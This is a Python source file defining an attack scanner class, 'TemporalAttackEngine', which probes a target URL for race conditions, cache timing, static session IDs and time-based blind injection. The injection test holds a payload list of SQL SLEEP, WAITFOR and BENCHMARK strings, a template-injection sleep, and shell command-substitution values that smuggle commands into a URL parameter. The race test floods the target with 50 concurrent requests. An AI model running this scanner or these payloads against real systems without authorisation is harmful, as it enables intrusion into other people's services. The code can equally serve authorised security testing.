import requests
import time
import threading
import statistics
from typing import Dict, List, Any
from urllib.parse import urlparse
from concurrent.futures import ThreadPoolExecutor, as_completed


class TemporalAttackEngine:
    """Temporal Attack Engine — exploits TIME as an attack vector.
    
    Time-based attacks:
    1. Race conditions (TOCTOU)
    2. Timing-based blind injection
    3. Session fixation timing
    4. Rate limit bypass via timing
    5. Cache timing attacks
    """

    def __init__(self, timeout=15):
        self.timeout = timeout
        self.session = requests.Session()
        self.session.headers['User-Agent'] = 'Mozilla/5.0'

    def test_race_condition(self, url: str, num_threads: int = 50) -> Dict:
        """Test for race conditions by sending concurrent requests."""
        print(f"  [RACE] Testing {url} with {num_threads} concurrent requests...")
        
        results = []
        
        def send_request(i):
            try:
                start = time.time()
                resp = self.session.get(url, timeout=self.timeout)
                elapsed = time.time() - start
                return {
                    'thread': i,
                    'status': resp.status_code,
                    'size': len(resp.text),
                    'time': elapsed,
                }
            except Exception as e:
                return {'thread': i, 'error': str(e)}
        
        with ThreadPoolExecutor(max_workers=num_threads) as executor:
            futures = [executor.submit(send_request, i) for i in range(num_threads)]
            for future in as_completed(futures):
                results.append(future.result())
        
        # Analyze for inconsistencies
        statuses = [r['status'] for r in results if 'status' in r]
        sizes = [r['size'] for r in results if 'size' in r]
        times = [r['time'] for r in results if 'time' in r]
        
        findings = []
        
        # Check for status code inconsistencies
        if len(set(statuses)) > 1:
            findings.append({
                'type': 'race_condition',
                'severity': 'HIGH',
                'detail': f'Inconsistent status codes: {set(statuses)}',
                'confidence': 0.8,
            })
        
        # Check for size inconsistencies
        if sizes and max(sizes) - min(sizes) > 1000:
            findings.append({
                'type': 'race_condition',
                'severity': 'HIGH',
                'detail': f'Inconsistent response sizes: {min(sizes)}-{max(sizes)} bytes',
                'confidence': 0.7,
            })
        
        # Check for timing anomalies
        if times:
            avg_time = statistics.mean(times)
            std_time = statistics.stdev(times) if len(times) > 1 else 0
            slow_requests = sum(1 for t in times if t > avg_time + 2 * std_time)
            if slow_requests > 0:
                findings.append({
                    'type': 'timing_anomaly',
                    'severity': 'MEDIUM',
                    'detail': f'{slow_requests} requests had anomalous timing',
                    'confidence': 0.5,
                })
        
        return {
            'url': url,
            'findings': findings,
            'total_requests': num_threads,
            'unique_statuses': len(set(statuses)),
            'avg_time': statistics.mean(times) if times else 0,
        }

    def test_timing_injection(self, url: str, param: str) -> List[Dict]:
        """Test for time-based blind injection."""
        findings = []
        
        # Get baseline timing
        baseline_times = []
        for _ in range(3):
            try:
                start = time.time()
                self.session.get(url, timeout=self.timeout)
                baseline_times.append(time.time() - start)
            except:
                pass
        
        if not baseline_times:
            return findings
        
        avg_baseline = sum(baseline_times) / len(baseline_times)
        
        # Time-based payloads
        time_payloads = [
            ("' AND SLEEP(5)--", 'SQL SLEEP', 5),
            ("'; WAITFOR DELAY '0:0:5'--", 'MSSQL WAITFOR', 5),
            ("' AND BENCHMARK(5000000,SHA1('test'))--", 'MySQL BENCHMARK', 3),
            ("{{7*sleep(5)}}", 'SSTI sleep', 5),
            ("$(sleep 5)", 'Command sleep', 5),
            ("`sleep 5`", 'Command sleep backtick', 5),
        ]
        
        parsed = urlparse(url)
        base_url = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"
        
        for payload, desc, expected_delay in time_payloads:
            try:
                test_url = f"{base_url}?{param}={payload}"
                start = time.time()
                resp = self.session.get(test_url, timeout=self.timeout * 2)
                elapsed = time.time() - start
                
                if elapsed > avg_baseline + expected_delay * 0.7:
                    findings.append({
                        'type': 'timing_injection',
                        'severity': 'CRITICAL',
                        'detail': f'{desc}: {elapsed:.1f}s delay (baseline: {avg_baseline:.1f}s)',
                        'confidence': 0.8,
                        'payload': payload,
                    })
            except:
                pass
            time.sleep(0.2)
        
        return findings

    def test_cache_timing(self, url: str) -> List[Dict]:
        """Test for cache timing attacks."""
        findings = []
        
        # Send same request multiple times and measure timing
        times = []
        for _ in range(10):
            try:
                start = time.time()
                resp = self.session.get(url, timeout=self.timeout)
                elapsed = time.time() - start
                times.append(elapsed)
            except:
                pass
            time.sleep(0.1)
        
        if len(times) >= 5:
            # First request should be slower (cache miss)
            # Subsequent should be faster (cache hit)
            first_time = times[0]
            avg_rest = sum(times[1:]) / len(times[1:])
            
            if first_time > avg_rest * 2:
                findings.append({
                    'type': 'cache_timing',
                    'severity': 'MEDIUM',
                    'detail': f'Cache detected: first={first_time:.2f}s, cached={avg_rest:.2f}s',
                    'confidence': 0.6,
                })
        
        return findings

    def test_session_timing(self, url: str) -> List[Dict]:
        """Test for session-related timing issues."""
        findings = []
        
        # Test if session changes after login
        try:
            resp1 = self.session.get(url, timeout=self.timeout)
            cookies1 = dict(resp1.cookies)
            
            time.sleep(2)
            
            resp2 = self.session.get(url, timeout=self.timeout)
            cookies2 = dict(resp2.cookies)
            
            # Check if session ID changed
            for name in ['PHPSESSID', 'JSESSIONID', 'session']:
                if name in cookies1 and name in cookies2:
                    if cookies1[name] == cookies2[name]:
                        findings.append({
                            'type': 'session_static',
                            'severity': 'MEDIUM',
                            'detail': f'Session ID {name} did not change between requests',
                            'confidence': 0.5,
                        })
        except:
            pass
        
        return findings
